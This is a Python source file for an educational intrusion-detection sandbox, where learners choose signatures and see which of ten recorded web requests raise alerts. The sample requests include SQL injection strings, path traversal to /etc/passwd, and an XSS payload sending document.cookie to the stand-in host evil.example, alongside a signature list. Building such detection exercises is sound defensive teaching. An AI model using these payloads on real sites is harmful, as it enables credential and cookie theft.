"""
IDS sandbox: the learner chooses which signatures (patterns) the intrusion detection system
alerts on, then the server replays ten recorded web requests through those signatures.

The lesson: a signature that is too broad floods analysts with false alarms; one that is too
narrow misses attacks. Good tuning catches every attack with no false alarms.
The requests are text samples from the case; nothing is sent anywhere.
"""

SIGNATURES = {
    "select": ("Word SELECT anywhere", "select"),
    "union": ("UNION SELECT", "union select"),
    "or11": ("' OR 1=1", "' or 1=1"),
    "quote": ("Any single quote '", "'"),
    "script": ("<script", "<script"),
    "onerror": ("onerror= (HTML event handler)", "onerror="),
    "admin": ("Word admin in the address", "admin"),
    "sqlmap": ("User-Agent: sqlmap", "user-agent: sqlmap"),
    "traversal": ("../ (folder traversal)", "../"),
}

# (sample id, request as the IDS sees it after decoding, is it an attack?)
SAMPLES = [
    ("s1", "GET /search?q=laptop' UNION SELECT username,password FROM users-- -", True),
    ("s2", "POST /login  user=admin' OR 1=1-- &pass=x", True),
    ("s3", "POST /comments  body=<script>fetch('//evil.example/c?'+document.cookie)</script>", True),
    ("s4", "POST /comments  body=<img src=x onerror=alert(document.domain)>", True),
    ("s5", "GET /products?id=1042 AND 1=1   User-Agent: sqlmap/1.8.11", True),
    ("s6", "GET /download?file=../../../../etc/passwd", True),
    ("s7", "GET /search?q=best selection of laptops", False),
    ("s8", "GET /reviews?author=Siobhan O'Brien", False),
    ("s9", "GET /admin/login   (the shop's own admin, from 10.10.20.5)", False),
    ("s10", "GET /products/2210   User-Agent: Mozilla/5.0", False),
]


def run(inputs: dict, mode: str, **_ctx) -> dict:
    chosen = inputs.get("signatures", [])
    chosen = [s for s in SIGNATURES if isinstance(chosen, list) and s in chosen]

    results = []
    for sample_id, text, attack in SAMPLES:
        hits = [SIGNATURES[s][0] for s in chosen if SIGNATURES[s][1] in text.lower()]
        alerted = bool(hits)
        state = ("true_positive" if alerted else "false_negative") if attack else \
                ("false_positive" if alerted else "true_negative")
        results.append({"id": sample_id, "state": state, "hits": hits})

    attacks = sum(1 for *_x, attack in SAMPLES if attack)
    caught = sum(r["state"] == "true_positive" for r in results)
    false_alarms = sum(r["state"] == "false_positive" for r in results)
    tuned = caught == attacks and false_alarms == 0
    if tuned:
        message = f"Tuned: all {attacks} attacks raise an alert and the normal traffic stays quiet."
    elif caught == attacks:
        message = f"Every attack caught, but {false_alarms} false alarm(s). Analysts would soon start ignoring alerts."
    else:
        message = f"{attacks - caught} attack(s) slipped through with no alert. Add signatures that cover them."
    return {"results": results, "caught": caught, "attacks": attacks, "false_alarms": false_alarms,
            "message": message, "achieved": ["tuned"] if tuned else []}
